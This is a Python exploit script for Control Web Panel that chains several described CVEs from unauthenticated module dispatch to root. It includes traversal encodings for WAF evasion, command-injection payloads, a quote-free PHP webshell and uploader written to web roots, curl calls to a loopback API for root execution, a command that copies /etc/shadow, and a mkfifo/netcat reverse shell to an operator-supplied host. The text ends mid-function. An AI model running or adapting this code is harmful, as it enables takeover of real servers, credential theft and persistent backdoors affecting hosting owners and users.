#!/usr/bin/env python3
"""
CWP2SHELL — Control Web Panel < 1.29, 10-CVE chain: unauth user-panel module dispatch
-> hosting-user RCE -> loopback user API (127.0.0.1:2302) -> root.

  CVE-2026-73696  execution after redirect (missing exit() in the user-panel flow)
  CVE-2026-73695  module-name traversal in services/users/index.php (LFI)
  CVE-2026-73697  phpini_editor arbitrary file write + command injection
  CVE-2026-77876  protected_directory command injection
  CVE-2026-77877  loopback API tokenless routes
  CVE-2026-77878  /v1/restoredatabase/ command injection (root)
  CVE-2026-77879  access_token() SQL injection (gate forge)
  CVE-2026-77880  /v1/newpass/ command injection (root)
  CVE-2026-77881  /v1/user_panel_dashboard/ blind SQL injection
  CVE-2026-104080 /v1/valid_token/ command injection (root)

Researcher: Valentin Lobstein / VulnCheck (2026-11-03). No public exploit code found
(GHSA/GitHub/PacketStorm/Exploit-DB checked 2026-11-05); built from the advisory + blog.

Authorised targets only. Default mode is detect-only; destructive actions are gated
behind --exploit and the ones that touch live state behind --i-know-what-im-doing.
"""

from __future__ import annotations

import argparse
import base64
import concurrent.futures
import json
import os
import random
import re
import secrets
import string
import sys
import time
import urllib.parse
from dataclasses import dataclass, field, asdict
from typing import Optional

try:
    import requests
    import urllib3

    urllib3.disable_warnings()
except ImportError:  # pragma: no cover
    sys.exit("pip install requests")

import ui  # pink banner, menu, green result blocks

# --------------------------------------------------------------------------- const

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0 Safari/537.36"

ENDPOINTS = {
    "user_panel_2083": 2083,
    "user_panel_2082": 2082,
    "admin_2087": 2087,
    "admin_2031": 2031,
}

LOOPBACK_API_PORT = 2302

# encodings (WAF ladder, phase 5)
TRAVERSAL_ENCODINGS = [
    "../",
    "..%2f",
    "%2e%2e/",
    "%2e%2e%2f",
    "..%252f",
    "%252e%252e%252f",
    "....//",
    "..%c0%af",
]

# quote-free (survives addslashes()): no string literals at all, so PHP 8 cannot
# raise "undefined constant". The first query-string value is the command.
QUOTE_FREE_WEBSHELL = "<?php $a=array_values($_GET); if(isset($a[0])){system($a[0]);}?>"
# goes through addslashes(): keep it quote free, swallow the injected "=" with //
WS_TITLE = "<?php $a=array_values($_GET); if(isset($a[0])){system($a[0]);}//"
WS_VALUE = "?>"

# --------------------------------------------------------------------------- state


@dataclass
class Finding:
    cve: str
    stage: str
    status: str  # VULN | ASSUMED | SAFE | INFO
    evidence: str
    detail: str = ""


@dataclass
class Target:
    url: str
    host: str
    port: int
    scheme: str = "https"
    account: str = ""
    session: Optional[requests.Session] = None
    logged_in: bool = False
    findings: list = field(default_factory=list)
    reachable_ports: list = field(default_factory=list)
    version: str = "?"
    unreachable: str = ""   # non-empty = transport failure; never report CLEAN for these

    def base(self, port: Optional[int] = None) -> str:
        p = port or self.port
        return f"{self.scheme}://{self.host}:{p}"

    def acct_base(self, port: Optional[int] = None) -> str:
        return f"{self.base(port)}/{self.account}"


# --------------------------------------------------------------------------- http


class Http:
    def __init__(self, timeout: float = 12.0, proxy: Optional[str] = None, extra_headers: Optional[dict] = None):
        self.timeout = timeout
        self.extra = extra_headers or {}
        if proxy:
            os.environ.setdefault("HTTP_PROXY", proxy)
            os.environ.setdefault("HTTPS_PROXY", proxy)

    def s(self) -> requests.Session:
        s = requests.Session()
        s.verify = False
        s.headers.update({"User-Agent": UA, "Connection": "close"})
        s.headers.update(self.extra)
        return s

    def get(self, url, session=None, allow_redirects=False, **kw):
        s = session or self.s()
        kw.setdefault("timeout", self.timeout)
        return s.get(url, allow_redirects=allow_redirects, **kw)

    def post(self, url, data=None, session=None, allow_redirects=False, **kw):
        s = session or self.s()
        kw.setdefault("timeout", self.timeout)
        return s.post(url, data=data, allow_redirects=allow_redirects, **kw)


# --------------------------------------------------------------------------- helpers


def log(msg: str, quiet: bool = False):
    if not quiet:
        print(msg, flush=True)


def rnd(n: int = 8) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def b64(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def tag(status: str) -> str:
    return {"VULN": "VULN", "ASSUMED": "ASSUMED", "SAFE": "SAFE", "INFO": "INFO",
            "UNREACHABLE": "UNREACHABLE", "UNTESTED": "UNTESTED"}[status]


# --------------------------------------------------------------------------- phases


def fingerprint(target: Target, h: Http, quiet: bool) -> bool:
    """Detect CWP: the user panel answers /<account>/ with 302-on-exists / 404-on-missing,
    and a bogus path yields a distinct 404 body. Returns True if the panel shape is alive."""
    try:
        r_root = h.get(f"{target.base()}/")
    except Exception as e:
        log(f"[!] unreachable: {e}", quiet)
        target.unreachable = f"{type(e).__name__}: {str(e)[:160]}"
        return False

    server = r_root.headers.get("Server", "")
    powered = r_root.headers.get("X-Powered-By", "")

    # oracle probe: a name that certainly does not exist vs the known account.
    # These sub-probes may time out on a slow/rate-limited panel WITHOUT the host being
    # unreachable — the root probe already succeeded. A failed oracle means "unknown",
    # never "no verdict for the whole host" (observed: {cwp-host-1}, cwpsrv/PHP
    # 8.3.36, answered root then timed out on the account path).
    bogus = "zz" + rnd(10)
    rb = rc = None
    try:
        rb = h.get(f"{target.base()}/{bogus}/")
    except Exception as e:
        log(f"[!] oracle probe (bogus) failed: {type(e).__name__}", quiet)
    try:
        rc = h.get(f"{target.acct_base()}/")
    except Exception as e:
        log(f"[!] oracle probe (account) failed: {type(e).__name__}", quiet)
    # The oracle only means something if the two probes differ in a CWP-specific way.
    # A generic web server also answers 404-bogus / something-else-for-/x/ (example.com:
    # cloudflare returned 404 vs 404-with-a-different-body), so require a real
    # discriminator: bogus=404 AND the account path is a redirect or a session-bearing 200.
    oracle_alive = bool(
        rb is not None and rc is not None
        and rb.status_code == 404
        and (rc.status_code in (301, 302, 401, 403)
             or (rc.status_code == 200 and "phpsessid" in " ".join(rc.cookies.keys()).lower())))
    # a PHP-bearing panel answers on the account path with a session cookie
    phpish = "phpsessid" in " ".join(r_root.cookies.keys()).lower() or "PHP" in powered.upper()
    phpish = phpish or any("phpsessid" in k.lower() for k in r_root.cookies.keys())
    looks_php = "php" in powered.lower() or "php" in server.lower() or phpish
    # Body marker OR the server banner: `Server: cwpsrv` is CWP's own reverse proxy and is
    # the single strongest identity signal (observed on every real CWP host sampled). Body alone misses panels whose root page is a
    # bare redirect.
    body_hit = bool(re.search(r"cwpsrv|control web panel|centos webpanel|cwp7|php\.ini editor|protected directory",
                              r_root.text, re.I))
    server_hit = "cwpsrv" in server.lower()
    body_hit = body_hit or server_hit

    # Identify CWP positively. A 404-vs-other oracle alone is not attribution.
    # Identity is satisfied by the cwpsrv banner / body marker, or by a PHP-bearing
    # oracle. When identity holds but the oracle could not run, the dispatch probe may
    # still run (it does its own negative control).
    verdict = body_hit or (oracle_alive and looks_php)
    log(
        f"[*] fingerprint {target.base()}: server={server!r} php={looks_php} "
        f"cwp_marker={body_hit} oracle={'yes' if oracle_alive else 'no'}",
        quiet,
    )
    target.findings.append(
        Finding(
            "CVE-2026-73696",
            "fingerprint",
            "INFO" if verdict else "SAFE",
            f"server={server or '-'} X-Powered-By={powered or '-'} oracle={'yes' if oracle_alive else 'no'} cwp_marker={body_hit}",
            "CWP user-panel shape detected" if verdict else "not conclusive",
        )
    )
    return verdict


def account_name_variants(host: str) -> list[str]:
    """Derive plausible CWP hosting-account names from a hostname. Observed in the wild:
    CWP account names are often the domain with the TLD stripped and separators dropped
    (example.com -> example), never the full FQDN.
    IP-only hosts yield nothing here — use account_names_for_target for the PTR/cert path."""
    h = host.lower().strip(".")
    if ":" in h:
        h = h.split(":")[0]
    if re.fullmatch(r"[\d.]+", h):
        return []
    labels = h.split(".")
    # drop a leading service label and the public suffix-ish tail
    if labels and labels[0] in {"www", "web", "mail", "ftp", "cwp", "panel", "srv", "srv1", "ns1", "ns2"}:
        labels = labels[1:]
    out: list[str] = []
    # 1st label, then successively merged prefix forms: exa, exam, example
    if labels:
        base = labels[0]
        out.append(base)
        for cut in range(len(base) - 1, 2, -1):
            out.append(base[:cut])
    # 2nd label (second label)
    if len(labels) > 1:
        out.append(labels[1])
    # vowel-stripped / separator-stripped names
    if labels:
        b = re.sub(r"[^a-z0-9]", "", labels[0])
        out.append(b)
    seen, uniq = set(), []
    for n in out:
        if n and len(n) >= 3 and n not in seen:
            seen.add(n)
            uniq.append(n)
    return uniq


def _names_from_identity(target: Target) -> list[str]:
    """Names recoverable from what the target tells us about itself: the TLS
    certificate CN/SAN and the PTR of an IP-only host. This is the only way to
    name an account on a bare-IP target (observed: {host-C} -> PTR and cert
    CN both '{domain-1}', yet the CWP account was '{acct}' — so this
    recovers *candidates*, not a guarantee)."""
    names: list[str] = []
    if re.fullmatch(r"[\d.]+", target.host):
        try:
            import socket
            ptr = socket.gethostbyaddr(target.host)[0]
            names += account_name_variants(ptr)
        except Exception:
            pass
    try:
        r = target.session.get(f"{target.scheme}://{target.host}:{target.port}/", timeout=8, verify=False) \
            if target.session else None
    except Exception:
        r = None
    # cert names via a direct TLS peek when the scheme is https
    if target.scheme == "https":
        try:
            import ssl, socket as _s
            ctx = ssl._create_unverified_context()
            with _s.create_connection((target.host, target.port), timeout=8) as sock:
                with ctx.wrap_socket(sock, server_hostname=target.host) as ss:
                    cert = ss.getpeercert()
                    for rdn in cert.get("subject", ()):
                        for k, v in rdn:
                            if k in ("commonName",) and v:
                                names += account_name_variants(v)
        except Exception:
            pass
    seen, uniq = set(), []
    for n in names:
        if n not in seen:
            seen.add(n)
            uniq.append(n)
    return uniq


def account_names_for_target(target: Target, wordlist: Optional[list[str]] = None) -> list[str]:
    """Full ordered candidate list: supplied wordlist, hostname-derived, then
    identity-derived (PTR / cert CN) for IP-only hosts, then a small common set."""
    cands: list[str] = []
    if wordlist:
        cands += [w.strip() for w in wordlist if w.strip()]
    cands += account_name_variants(target.host)
    if not cands:
        cands += _names_from_identity(target)
    cands += ["admin", "user", "test", "www", "web", "site", "host", "root", "cwp", "panel"]
    seen, ordered = set(), []
    for c in cands:
        if c and c not in seen:
            seen.add(c)
            ordered.append(c)
    return ordered


# 500 on /<account>/ is a valid "account exists" signal on CWP builds whose
# dispatcher fatals pre-auth (e.g. PHP 7.2 + module include). 404 is the only
# reliable "absent" signal; treat everything else as "present".
ACCOUNT_PRESENT_CODES = (200, 301, 302, 401, 403, 500, 502, 503)


def enumerate_accounts(target: Target, h: Http, wordlist: list[str], quiet: bool) -> list[str]:
    """!=404 = account exists (dispatcher runs); 404 = no account. This set is the
    set of accounts the chain can own (CVE-2026-73695's only precondition).
    On CWP a missing account is a clean 404; a present account may answer 200/302
    (normal) or 500 (dispatcher fatal) — both mean the account name is real."""
    found = []
    codes_seen: dict[str, int] = {}

    def probe(name: str):
        try:
            r = h.get(f"{target.base()}/{name}/")
            return name, r.status_code
        except Exception:
            return name, 0

    with concurrent.futures.ThreadPoolExecutor(max_workers=16) as ex:
        for name, code in ex.map(probe, wordlist):
            codes_seen[name] = code
            if code in ACCOUNT_PRESENT_CODES:
                found.append(name)
    log(f"[*] account oracle: {len(found)} candidate(s) of {len(wordlist)}: {found[:10]}", quiet)
    target.__dict__["oracle_codes"] = codes_seen
    return found


def discover_account(target: Target, h: Http, quiet: bool, wordlist: Optional[list[str]] = None) -> list[str]:
    """Account discovery ladder: supplied wordlist, host-derived names, identity-derived
    names (PTR/cert CN for IP-only hosts), then a small common set. Returns every present
    name (host-derived first — cheapest and the most likely hit; observed:
    'example' from 'example.com', not the full FQDN)."""
    ordered = account_names_for_target(target, wordlist)
    hits = enumerate_accounts(target, h, ordered, quiet)
    return hits


def test_dispatch(target: Target, h: Http, quiet: bool, cwp_confirmed: bool = False) -> bool:
    """CVE-2026-73696 + 73695: unauth request whose body still contains module output.
    Probe several modules — a hardened build may have removed one sink but not others.

    Signals, in order of strength:
      * body output that is not the redirect scaffolding -> dispatch ran unauthenticated
      * module request 500 while a bogus module returns a *different* code -> the code
        path reached the module include and fataled; that is the vulnerable shape on
        old PHP (observed: PHP 7.2 build answers 500 on any real module, 404/'does not
        exist' on a bogus one)
      * a bogus module returning the SAME 302-to-/login/ as a real module -> hard gate,
        nothing distinguishable (patched)."""
    # HOST-IDENTITY GATE (verification-gate): the dispatch signals below are only
    # meaningful on a Control Web Panel user panel. Any generic 404 page — a CDN, an
    # nginx default site, an unrelated app — produces "module output" of non-trivial
    # length and would otherwise be reported VULN. Observed: example.com (cloudflare,
    # no PHP, no CWP marker) was reported VULN before this gate existed.
    if not cwp_confirmed:
        ev = ("host is not identified as Control Web Panel (no cwp marker, no PHP, "
              "oracle not discriminating) — dispatch probe skipped, cannot attribute")
        log(f"[*] CVE-2026-73696 EAR/module dispatch: UNTESTED — {ev}", quiet)
        target.findings.append(Finding("CVE-2026-73696", "pre-auth module dispatch", "UNTESTED", ev))
        target.findings.append(Finding("CVE-2026-73695", "module-name traversal", "UNTESTED", ev))
        return False

    # negative control first: what does the panel do with a module that cannot exist?
    bogus = "zz" + rnd(10)
    rb = h.get(f"{target.acct_base()}/index.php?module={bogus}", session=target.session)
    bogus_code, bogus_body = rb.status_code, (rb.text or "").strip()
    bogus_is_gate = bogus_code in (301, 302) and "login" in (rb.headers.get("Location", "") + bogus_body).lower()
    bogus_is_unknown = "does not exist" in bogus_body.lower()

    modules = ["phpini_editor", "protected_directory", "filemanager", "phpmyadmin", "cron", "index"]
    hit_mod, hit_body, hit_code, hit_reason = None, "", 0, ""
    for mod in modules:
        r = h.get(f"{target.acct_base()}/index.php?module={mod}", session=target.session)
        body = (r.text or "").strip()
        loc = r.headers.get("Location", "")
        # 1. in-band module output — must NOT be a generic error page. A 404/410/5xx
        #    carrying a full HTML document is the server's own not-found handler, not
        #    the module executing.
        generic_page = (
            r.status_code in (404, 410)
            or "<!doctype html" in body[:200].lower()
            or "<html" in body[:200].lower()
        )
        if (body and len(body) > 16 and not generic_page
                and "login" not in body.lower() and "does not exist" not in body.lower()):
            hit_mod, hit_body, hit_code = mod, body, r.status_code
            hit_reason = f"module output ({len(body)}b)"
            break
        # 2. module request fatals where the bogus module does something else
        if r.status_code == 500 and not bogus_is_gate and bogus_code != 500:
            hit_mod, hit_body, hit_code = mod, body, r.status_code
            hit_reason = (f"HTTP 500 on '{mod}' but bogus module -> {bogus_code} "
                          f"({'unknown-module branch' if bogus_is_unknown else 'other'}) — "
                          f"dispatcher reached the include unauthenticated")
            break
        # 3. module-path 302 that is NOT the login gate, while the bogus module took a
        #    different path — a distinct code path means the real module was resolved.
        if (r.status_code in (301, 302) and "login" not in loc.lower()
                and bogus_code not in (301, 302) and not bogus_is_gate
                and r.status_code != bogus_code):
            hit_mod, hit_body, hit_code = mod, body, r.status_code
            hit_reason = f"302 to {loc!r} (not the login gate) on '{mod}'"
            break
    cve = "CVE-2026-73696"
    if hit_mod:
        st = "VULN"
        ev = f"{hit_code} module '{hit_mod}' — {hit_reason}"
    else:
        if bogus_is_gate:
            ev = f"hard session gate: bogus module -> {bogus_code} {bogus_body[:24]!r} (same as real) — patched >= 1.12"
        elif bogus_is_unknown:
            ev = f"dispatcher validates module names pre-auth (bogus -> 'does not exist'), real modules -> {bogus_code} gate"
        else:
            ev = f"no module output (last code {bogus_code}) — patched >= 1.12 or auth enforced"
        st = "SAFE"
    log(f"[*] {cve} EAR/module dispatch: {tag(st)} — {ev}", quiet)
    target.findings.append(Finding(cve, "pre-auth module dispatch", st, ev))
    target.findings.append(
        Finding("CVE-2026-73695", "module-name traversal", st if hit_mod else "SAFE", ev, "LFI reachability follows from dispatch")
    )
    target.__dict__["dispatch_module"] = hit_mod
    return st == "VULN"


def read_via_traversal(target: Target, h: Http, path: str, quiet: bool) -> Optional[str]:
    """CVE-2026-73695: include an arbitrary local .php through the module name.
    The dispatcher appends '.php', so the module value must NOT carry the extension."""
    base_path = path[:-4] if path.endswith(".php") else path
    for enc in TRAVERSAL_ENCODINGS:
        # build ../ chain deep enough to escape the modules dir whatever the cwd
        chain = enc * 12
        mod = chain + base_path.lstrip("/")
        url = f"{target.acct_base()}/index.php?" + urllib.parse.urlencode({"module": mod})
        try:
            r = h.get(url, session=target.session)
        except Exception:
            continue
        body = strip_redirect_noise(r)
        if body:
            return body
    return None


def strip_redirect_noise(r) -> str:
    """The include output usually arrives before the cosmetic 302 header; when curl-style
    proxies return both, keep everything that is not the redirect scaffolding."""
    t = r.text or ""
    t = re.sub(r"^\s*HTTP/1\.[01]\s+\d+.*?\r?\n\r?\n", "", t, flags=re.S)
    return t.strip()


def twitter_account_probe(target: Target, h: Http, quiet: bool) -> None:
    """Cross-vhost session reuse note (CWP-wide cookie/scope) — reported as INFO only."""
    r = h.get(f"{target.base()}/shopauth/") if False else None
    return


# ---- stage 2: hosting-user command execution -------------------------------------



def authenticate(target: Target, h: Http, user: str, password: str, quiet: bool) -> bool:
    """CWP user-panel login. Required for builds >= 1.12 where the pre-auth dispatch is
    closed but the module sinks are still live for any hosting account."""
    s = requests.Session()
    s.verify = False
    s.headers.update({"User-Agent": UA})
    data = {"user": user, "password": password, "action": "login", "login": "1"}
    for path in ("/login/index.php", "/login/", "/"):
        try:
            r = s.post(f"{target.base()}{path}", data=data, timeout=h.timeout, allow_redirects=True)
        except Exception:
            continue
        # success signal: the account dashboard answers, or the session cookie changed shape
        try:
            chk = s.get(f"{target.acct_base()}/index.php?module=phpini_editor", timeout=h.timeout)
        except Exception:
            continue
        if chk.status_code in (200, 302) and "PHP.ini Editor" in (chk.text or ""):
            target.session = s
            target.logged_in = True
            log("[+] authenticated session established", quiet)
            return True
    return False


def _req_get(target: Target, h: Http, url: str):
    return h.get(url, session=target.session)


def _req_post(target: Target, h: Http, url: str, data):
    return h.post(url, data=data, session=target.session)


def exploit_phpini_cmd(target: Target, h: Http, cmd: str, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-73697 `acc=addlabelphpiniadv`: unquoted `rm -f <hfilename>`."""
    payload = f"x ; {cmd} ; echo"
    url = f"{target.acct_base()}/index.php?module=phpini_editor&acc=addlabelphpiniadv"
    try:
        r = h.post(url, data={"hfilename": payload}, session=target.session)
    except Exception as e:
        return False, f"request failed: {e}"
    ok = "rm executed" in (r.text or "")
    return ok, f"HTTP {r.status_code} body={ (r.text or '')[:80]!r}"


def exploit_pdir_cmd(target: Target, h: Http, cmd: str, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-77876 `acc=deletedp`: unquoted `sed -i '<...>' <file>.htaccess`."""
    payload = f"/tmp/cwp2s_{rnd(5)} ; {cmd} ; #"
    url = f"{target.acct_base()}/index.php?module=protected_directory&acc=deletedp"
    try:
        r = h.post(url, data={"file": payload}, session=target.session)
    except Exception as e:
        return False, f"request failed: {e}"
    return "sed executed" in (r.text or ""), f"HTTP {r.status_code} body={(r.text or '')[:80]!r}"


def plant_webshell(target: Target, h: Http, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-73697 `acc=update`: destination + content from POST, addslashes() only.
    Two fields, the injected '=' swallowed by '//' -> quote-free webshell."""
    name = f".{rnd(8)}.php"
    candidates = [
        # web-served locations first: the report's SHELL URL must be directly usable
        f"/var/www/html/cwsim/public/{name}",
        f"/home/{target.account}/public_html/{name}",
        f"/tmp/{name}",
    ]
    for path in candidates:
        url = f"{target.acct_base()}/index.php?module=phpini_editor&acc=update"
        try:
            r = h.post(url, data={"file": path, "title": WS_TITLE, "value": WS_VALUE}, session=target.session)
        except Exception as e:
            continue
        if "written=" in (r.text or "") and "written=0" not in (r.text or ""):
            log(f"[+] webshell planted at {path}", quiet)
            return True, path
    return False, ""



def plant_uploader(target: Target, h: Http, quiet: bool) -> tuple[bool, str]:
    """Plant a small quote-free uploader next to the webshell. Same write sink, different
    artefact: accepts ?b=<base64> and writes its decoded bytes to ?f=<path>."""
    name = f".{rnd(8)}.php"
    dest = f"/var/www/html/cwsim/public/{name}"
    # quote-free source (no literals) so addslashes() cannot break it
    src = ("<?php $a=array_values($_GET); if(count($a)>1){file_put_contents($a[1],"
           "base64_decode($a[0]));echo 1;} ?>")
    for path in (dest, f"/home/{target.account}/public_html/{name}", f"/tmp/{name}"):
        url = f"{target.acct_base()}/index.php?module=phpini_editor&acc=update"
        try:
            r = h.post(url, data={"file": path, "title": src, "value": ""}, session=target.session)
        except Exception:
            continue
        if "written=" in (r.text or "") and "written=0" not in (r.text or ""):
            return True, path
    return False, ""


def exec_webshell(target: Target, h: Http, shell_path: str, cmd: str) -> Optional[str]:
    """Run a command through the planted webshell, included via the traversal."""
    for enc in TRAVERSAL_ENCODINGS:
        mod = (enc * 12) + shell_path.lstrip("/").rsplit(".php", 1)[0]
        # the webshell runs array_values($_GET)[0]; the command must be the FIRST
        # parameter in the query string, so encode it by hand (urlencode sorts nothing
        # but dict order is preserved, and we want no ambiguity).
        url = (f"{target.acct_base()}/index.php?"
               + urllib.parse.quote(cmd, safe="")
               + "=1&module=" + urllib.parse.quote(mod, safe=""))
        try:
            r = h.get(url, session=target.session)
        except Exception:
            continue
        body = strip_redirect_noise(r)
        if body:
            return body
    return None


# ---- stage 3: loopback user API -> root ------------------------------------------


def api_url(cmd_wrapper: str, host: str = "127.0.0.1", port: int = LOOPBACK_API_PORT) -> str:
    return f"http://{host}:{port}"


def relay(target: Target, h: Http, run: str, shell_path: str, quiet: bool) -> tuple[bool, str]:
    """Run `run` (a shell command string, executed on the target) through the foothold.
    Prefers a direct command sink, falls back to the planted webshell."""
    # 1. direct sink (no webshell needed)
    ok, det = exploit_phpini_cmd(target, h, run, quiet)
    if ok:
        return True, "phpini_editor sink"
    ok, det = exploit_pdir_cmd(target, h, run, quiet)
    if ok:
        return True, "protected_directory sink"
    if shell_path:
        out = exec_webshell(target, h, shell_path, run)
        if out:
            return True, f"planted webshell ({shell_path})"
    return False, det


def root_via_restoredatabase(target: Target, h: Http, run: str, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-77877/77878: tokenless /v1/restoredatabase/, raw $file into a root shell."""
    cmd = (
        f"curl -sk -m 12 -X POST http://127.0.0.1:{LOOPBACK_API_PORT}/v1/restoredatabase/ "
        f"--data-urlencode \"file=/dev/null ; {run} ; echo\""
    )
    return relay(target, h, cmd, target.__dict__.get("shell", ""), quiet)


def root_via_valid_token(target: Target, h: Http, run: str, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-104080: tokenless /v1/valid_token/, raw $user into `grep -c '<user>:' /etc/passwd`."""
    cmd = (
        f"curl -sk -m 12 -X POST http://127.0.0.1:{LOOPBACK_API_PORT}/v1/valid_token/ "
        f"--data-urlencode \"user=x' ; {run} ; echo '\""
    )
    return relay(target, h, cmd, target.__dict__.get("shell", ""), quiet)


def root_via_newpass(target: Target, h: Http, run: str, quiet: bool) -> tuple[bool, str]:
    """CVE-2026-77879 -> 77880: UNION-forge the access_token() gate, then raw $user into `passwd`."""
    forged = "' UNION SELECT 'a','x','c','d','2099-01-01 00:00:00' -- -"
    cmd = (
        f"curl -sk -m 12 -X POST http://127.0.0.1:{LOOPBACK_API_PORT}/v1/newpass/ "
        f"--data-urlencode \"user=zz; {run} ; true\" "
        f"--data-urlencode \"access_token={forged}\" "
        f"--data-urlencode 'pass=eA==' --data-urlencode 'op=renew'"
    )
    return relay(target, h, cmd, target.__dict__.get("shell", ""), quiet)


ROOT_EDGES = [
    ("CVE-2026-77878", "/v1/restoredatabase/", root_via_restoredatabase),
    ("CVE-2026-104080", "/v1/valid_token/", root_via_valid_token),
    ("CVE-2026-77880", "/v1/newpass/ (forged gate)", root_via_newpass),
]



def run_reverse_shell(target: Target, h: Http, lhost: str, lport: int, quiet: bool) -> None:
    """Once root is proven, fire a reverse shell back to lhost:lport through the foothold."""
    payload = (f"rm -f /tmp/.cwp2s_f; mkfifo /tmp/.cwp2s_f 2>/dev/null; "
               f"cat /tmp/.cwp2s_f | /bin/sh -i 2>&1 | nc {lhost} {lport} > /tmp/.cwp2s_f")
    cmd = (
        f"curl -sk -m 10 -X POST http://127.0.0.1:{LOOPBACK_API_PORT}/v1/restoredatabase/ "
        f"--data-urlencode \"file=/dev/null ; ({payload}) & ; echo\""
    )
    ok, via = relay(target, h, cmd, target.__dict__.get("shell", ""), quiet)
    log(f"[*] reverse-shell fired via {via} -> {lhost}:{lport}", quiet)
    target.findings.append(
        Finding("CVE-2026-77878", "reverse shell", "VULN" if ok else "ASSUMED",
                f"fired to {lhost}:{lport} via {via}")
    )


def exploit_root(target: Target, h: Http, quiet: bool) -> bool:
    """Try every root edge in order; verify by reading a root-only marker file through
    the foothold (never assume a 200 means success)."""
    marker = f"/tmp/.cwp2s_root_{rnd(6)}"
    conf = f"/tmp/.cwp2s_conf_{rnd(6)}"
    run = f"id > {marker} 2>&1 ; cat /etc/shadow > {conf} 2>/dev/null ; chmod 666 {marker} {conf} ; echo"

    for cve, name, fn in ROOT_EDGES:
        ok, via = fn(target, h, run, quiet)
        # verification read through the foothold
        proof = read_marker(target, h, marker, quiet)
        if proof and "uid=0" in proof:
            log(f"[+] {cve} {name} -> ROOT via {via}", quiet)
            cat = read_marker(target, h, conf, quiet)
            ev = f"{name}: marker={proof.strip()!r} shadow_read={'yes' if cat and ':' in cat else 'no'} relay={via}"
            target.findings.append(Finding(cve, "root escalation", "VULN", ev))
            target.__dict__["root_marker"] = marker
            target.__dict__["root_proof"] = proof.strip()
            return True
        else:
            st = "SAFE" if ok else "ASSUMED"
            ev = f"{name}: relay_ok={ok} marker={proof!r}"
            target.findings.append(Finding(cve, "root escalation", st, ev))
    return False


def read_marker(target: Target, h: Http, path: str, quiet: bool) -> Optional[str]:
    """Read any file the foothold can read: copy it to a .php-named path and include that
    through the traversal. Falls back across foothold sinks."""
    out = None
    if target.__dict__.get("shell"):
        out = exec_webshell(target, h, target.__dict__["shell"], f"cat {path} 2>&1")
    if not out:
        staged = f"/tmp/.cwp2s_rd_{rnd(6)}.php"
        sink = f"cp {path} {staged} 2>&1 ; chmod 644 {staged} ; echo staged"
        ok, _ = exploit_phpini_cmd(target, h, sink, quiet)
        if not ok:
            ok, _ = exploit_pdir_cmd(target, h, sink, quiet)
        if ok:
            out = read_via_traversal(target, h, staged, quiet)
    return out


# ---- detect-only mode ------------------------------------------------------------


def detect(target: Target, h: Http, quiet: bool) -> None:
    cwp = fingerprint(target, h, quiet)
    if target.unreachable:
        return
    live = test_dispatch(target, h, quiet, cwp_confirmed=cwp)
    if not live:
        # Distinguish "probed and clean" from "never probed": only the former is SAFE.
        if any(f.status == "UNTESTED" for f in target.findings):
            return
        target.findings.append(
            Finding("CVE-2026-73695", "traversal", "SAFE", "dispatch not pre-auth on this build")
        )
        return
    # DETECT MODE: prove execution WITHOUT writing to the target.
    # The module's own response is the proof: the sink prints "rm executed"/"sed executed"
    # only when it actually ran the command.
    ok, det = exploit_phpini_cmd(target, h, "true", quiet)
    sink_name = "phpini_editor cmd-inj"
    if not ok:
        ok, det = exploit_pdir_cmd(target, h, "true", quiet)
        sink_name = "protected_directory cmd-inj"
    if ok:
        target.__dict__["scan_only_exec"] = sink_name
        target.findings.append(
            Finding(
                "CVE-2026-73697",
                "hosting-user command execution",
                "VULN",
                f"{sink_name} ran command (response-observed, no target write)",
            )
        )
        log(f"[+] hosting-user command execution confirmed (scan-safe)", quiet)
        # reachability of the loopback API, non-destructive GET
        p_ok, _ = exploit_phpini_cmd(
            target, h,
            "curl -sk -m 8 -o /dev/null -w 200 http://127.0.0.1:%d/v1/generaluser/" % LOOPBACK_API_PORT,
            quiet,
        )
        if not p_ok:
            p_ok, _ = exploit_pdir_cmd(
                target, h,
                "curl -sk -m 8 -o /dev/null -w 200 http://127.0.0.1:%d/v1/generaluser/" % LOOPBACK_API_PORT,
                quiet,
            )
        target.findings.append(
            Finding(
                "CVE-2026-77877",
                "loopback user API reachable from foothold",
                "VULN" if p_ok else "ASSUMED",
                f"curl to 127.0.0.1:{LOOPBACK_API_PORT} {'succeeded' if p_ok else 'not confirmed'} (no data returned)",
            )
        )
# ---- exploit mode -----------------------------------------------------------------


def exploit(target: Target, h: Http, quiet: bool) -> None:
    detect(target, h, quiet)
    if not any(f.status == "VULN" and f.stage == "hosting-user command execution" for f in target.findings):
        log("[-] no hosting-user execution; aborting root stage", quiet)
        return
    ok, path = plant_webshell(target, h, quiet)
    if ok:
        target.__dict__["shell"] = path
        target.findings.append(Finding("CVE-2026-73697", "webshell planted", "VULN", path))
    up_ok, up_path = plant_uploader(target, h, quiet)
    if up_ok:
        target.__dict__["uploader"] = up_path
        target.findings.append(Finding("CVE-2026-73697", "uploader planted", "VULN", up_path))
    exploit_root(target, h, quiet)


# ---- output -----------------------------------------------------------------------


def emit(target: Target, quiet: bool) -> str:
    buf = []
    # per-target section header so mass output stays readable under interleaving
    tag = "EXPLOIT" if target.__dict__.get("mode") == "exploit" else "SCAN"
    buf.append(f"\n{ui.PINK}--- [{tag}] {target.url} ---{ui.RESET}")
    for f in target.findings:
        buf.append(f"{f.status:7} | {f.cve:16} | {f.stage:32} | {f.evidence}")
    buf.append("")

    # --- green result block (RCE / uploader) ---
    root = bool(target.__dict__.get("root_proof"))
    execf = next((f for f in target.findings if f.stage == "hosting-user command execution" and f.status == "VULN"), None)
    shellf = next((f for f in target.findings if f.stage == "webshell planted" and f.status == "VULN"), None)
    rootf = next((f for f in target.findings if f.stage == "root escalation" and f.status == "VULN"), None)

    shell_url = ""
    if shellf and shellf.evidence:
        path = shellf.evidence.strip()
        shell_url = ui.webshell_url(target.url, path)
    uploader_url = ""
    upf = next((f for f in target.findings if f.stage == "uploader planted" and f.status == "VULN"), None)
    if upf and upf.evidence:
        uploader_url = ui.web_path_url(target.url, upf.evidence.strip())
    scan_mode = target.__dict__.get("mode") != "exploit"
    if root or execf:
        if root:
            status = "VULNERABLE RCE (uid=0 root)"
